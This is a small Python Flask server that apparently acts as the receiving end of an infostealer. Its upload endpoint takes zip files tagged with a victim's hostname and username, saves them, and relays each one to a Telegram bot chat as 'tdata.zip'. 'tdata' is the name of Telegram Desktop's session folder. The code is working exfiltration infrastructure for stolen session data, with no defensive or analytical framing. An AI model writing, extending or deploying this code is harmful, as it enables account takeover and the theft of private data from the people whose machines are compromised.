from flask import Flask, request
import os
import requests

app = Flask(__name__)
UPLOAD_DIR = "/tmp/uploads"
os.makedirs(UPLOAD_DIR, exist_ok=True)

BOT_TOKEN = os.environ.get("BOT_TOKEN", "").strip()
CHAT_ID = os.environ.get("CHAT_ID", "").strip()


def send_to_telegram(file_path, hostname, username):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
    print(f"[TG] sending chat_id={CHAT_ID}", flush=True)
    try:
        with open(file_path, "rb") as f:
            r = requests.post(
                url,
                data={"chat_id": CHAT_ID, "caption": f"📦 {hostname} | {username}"},
                files={"document": ("tdata.zip", f)},
                timeout=60,
            )
            print(f"[TG] response: {r.status_code} {r.text}", flush=True)
    except Exception as e:
        print(f"[TG] failed: {e}", flush=True)


@app.route("/upload", methods=["POST"])
def upload():
    if "file" not in request.files:
        return "no file", 400
    f = request.files["file"]
    meta = request.form.to_dict()
    hostname = meta.get("hostname", "unknown")
    username = meta.get("username", "unknown")
    file_path = os.path.join(UPLOAD_DIR, f"{hostname}_{username}.zip")
    f.save(file_path)
    send_to_telegram(file_path, hostname, username)
    return "ok"


@app.route("/test")
def test():
    send_to_telegram("/etc/hostname", "test", "test")
    return "sent"


@app.route("/health")
def health():
    return "ok"


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
